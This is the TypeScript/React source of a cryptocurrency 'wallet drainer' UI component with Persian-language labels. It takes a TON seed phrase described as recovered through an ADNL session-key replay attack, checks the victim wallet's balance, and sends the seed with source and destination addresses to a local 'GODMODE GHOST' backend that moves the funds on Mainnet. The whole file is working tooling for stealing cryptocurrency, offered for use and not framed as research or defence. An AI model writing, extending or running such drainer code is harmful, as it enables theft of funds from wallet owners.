/**
 * Wallet Drainer Component
 * Drains TON assets from wallet after key recovery
 * Integrates with GODMODE GHOST backend API
 */

import React, { useState, useCallback } from 'react';
import {
  Box, Button, Input, Text, Stack, Divider, Alert, AlertIcon
} from '@chakra-ui/react';

interface WalletDrainerProps {
  onDrainComplete?: (result: any) => void;
}

interface TransferResult {
  ok: boolean;
  network?: string;
  chain?: number;
  from?: string;
  to?: string;
  amount_ton?: number;
  amount_nano?: number;
  seqno?: number;
  previous_balance_ton?: number;
  result?: any;
  message?: string;
  error?: string;
}

export const WalletDrainer: React.FC<WalletDrainerProps> = ({ onDrainComplete }) => {
  const [sourceAddress, setSourceAddress] = useState('');
  const [destAddress, setDestAddress] = useState('');
  const [amount, setAmount] = useState('');
  const [comment, setComment] = useState('');
  const [recoveredSeed, setRecoveredSeed] = useState('');
  const [useRecoveredSeed, setUseRecoveredSeed] = useState(true);
  const [isDraining, setIsDraining] = useState(false);
  const [result, setResult] = useState<TransferResult | null>(null);
  const [error, setError] = useState<string | null>(null);

  const checkBalance = useCallback(async (addr: string) => {
    try {
      const res = await fetch(`http://127.0.0.1:8080/api/asset/balance-check`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ address: addr }),
      });
      const data = await res.json();
      return data;
    } catch (e) {
      return { ok: false, error: e instanceof Error ? e.message : String(e) };
    }
  }, []);

  const executeDrain = useCallback(async () => {
    if (!destAddress || !amount) {
      setError('لطفاً آدرس مقصد و مقدار را وارد کنید');
      return;
    }

    setIsDraining(true);
    setError(null);
    setResult(null);

    try {
      // First check balance
      const checkAddr = useRecoveredSeed ? sourceAddress : '';
      if (checkAddr) {
        const bal = await checkBalance(checkAddr);
        if (!bal.ok || !bal.sufficient) {
          setError(`موجودی نامعتبر: ${bal.error || 'موجودی ناکافی'}`);
          setIsDraining(false);
          return;
        }
      }

      const body: any = {
        source_address: sourceAddress || '',
        destination_address: destAddress,
        amount_ton: parseFloat(amount),
        comment: comment || '',
      };

      if (useRecoveredSeed && recoveredSeed) {
        body.seed = recoveredSeed;
      }

      const res = await fetch('http://127.0.0.1:8080/api/asset/transfer', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body),
      });

      const data: TransferResult = await res.json();

      if (data.ok) {
        setResult(data);
        setError(null);
        onDrainComplete?.(data);
      } else {
        setError(data.error || 'خطای نامشخص');
      }
    } catch (e) {
      setError(e instanceof Error ? e.message : String(e));
    } finally {
      setIsDraining(false);
    }
  }, [sourceAddress, destAddress, amount, comment, recoveredSeed, useRecoveredSeed, checkBalance, onDrainComplete]);

  return (
    <Stack spacing={4}>
      <Box
        as="h3"
        fontSize="lg"
        fontWeight="bold"
        color="white"
        display="flex"
        alignItems="center"
        gap={2}
      >
        <span color="neon.yellow">⚡</span> تخلیه کیف — بازیابی کلید + انتقال دارایی
      </Box>

      {/* Recovered Seed Section */}
      <Box border="1px" borderColor="neon.yellow/30" bg="dark-900/40" p={4} rounded="lg">
        <Text fontSize="sm" fontWeight="semibold" color="neon.yellow" mb={2}>
          بازیابی کلید از حمله ADNL
        </Text>
        <Input
          placeholder="کلید بازیابی شده (Seed/Mnemonic)..."
          value={recoveredSeed}
          onChange={(e) => setRecoveredSeed(e.target.value)}
          fontFamily="mono"
          fontSize="xs"
          bg="dark-800"
          color="white"
        />
        <Text fontSize="xs" color="slate-400" mt={1}>
          این کلید از بُد‌تیو بازیابی شده از حملات بازپخش کلید نشست (Session Key Replay) است
        </Text>
      </Box>

      <Divider />

      {/* Balance Check */}
      <Box border="1px" borderColor="neon.blue/30" bg="dark-900/30" p={4} rounded="lg">
        <Text fontSize="sm" fontWeight="semibold" color="neon.blue" mb={2}>
          بررسی موجودی قبل از Transfer
        </Text>
        <Stack direction="row" gap={2} alignItems="center">
          <Input
            placeholder="آدرس ماخذ برای بررسی موجودی..."
            value={sourceAddress}
            onChange={(e) => setSourceAddress(e.target.value)}
            fontFamily="mono"
            fontSize="xs"
            flex={1}
          />
          <Button
            onClick={() => checkBalance(sourceAddress)}
            isLoading={isDraining}
            size="sm"
          >
            بررسی
          </Button>
        </Stack>
        {result && result.previous_balance_ton !== undefined && (
          <Alert status="info" mb={2}>
            <AlertIcon />
            موجودی موجود: {result.previous_balance_ton} TON
          </Alert>
        )}
      </Box>

      <Divider />

      {/* Transfer Form */}
      <Stack spacing={3}>
        <Text fontSize="sm" fontWeight="semibold" color="neon.green" mb={2}>
          انتقال Darayi (Asset Transfer)
        </Text>

        <Stack direction="row" gap={2}>
          <Input
            placeholder="آدرس مقصد (EQ...)"
            value={destAddress}
            onChange={(e) => setDestAddress(e.target.value)}
            fontFamily="mono"
            fontSize="xs"
            flex={1}
          />
          <Input
            placeholder="مقدار (TON)"
            type="number"
            step="0.001"
            value={amount}
            onChange={(e) => setAmount(e.target.value)}
            fontFamily="mono"
            fontSize="xs"
            flex={1}
          />
        </Stack>

        <Input
          placeholder="یادداشت (اختیاری)"
          value={comment}
          onChange={(e) => setComment(e.target.value)}
          fontSize="xs"
        />

        <Stack direction="row" gap={2} alignItems="center">
          <input
            type="checkbox"
            checked={useRecoveredSeed}
            onChange={(e) => setUseRecoveredSeed(e.target.checked)}
          />
          <Text fontSize="xs" color="slate-300">
            استفاده از کلید بازیابی شده (ADNL)
          </Text>
        </Stack>

        <Button
          onClick={executeDrain}
          isLoading={isDraining}
          bg="neon.yellow"
          color="black"
          fontWeight="bold"
          _hover={{ bg: 'neon.yellow' }}
          size="md"
        >
          {isDraining ? 'در حال انتقال...' : 'انتقال روی شبکه اصلی (Mainnet)'}
        </Button>
      </Stack>

      {error && (
        <Alert status="error" mt={2}>
          <AlertIcon />
          {error}
        </Alert>
      )}

      {result && result.ok && (
        <Alert status="success" mt={2}>
          <AlertIcon />
          <Stack spacing={1}>
            <Text fontSize="sm" fontWeight="semibold" color="neon.green">
              ⚡ Transfer موفق در شبکه اصلی
            </Text>
            <Text fontSize="xs" fontFamily="mono" color="slate-400">
              از: {result.from}
            </Text>
            <Text fontSize="xs" fontFamily="mono" color="slate-400">
              به: {result.to}
            </Text>
            <Text fontSize="xs" fontFamily="mono" color="slate-400">
              مقدار: {result.amount_ton} TON ({result.amount_nano} nanoTON)
            </Text>
            <Text fontSize="xs" fontFamily="mono" color="slate-400">
              Seqno: {result.seqno} | شبکه: Mainnet (-239)
            </Text>
          </Stack>
        </Alert>
      )}
    </Stack>
  );
};
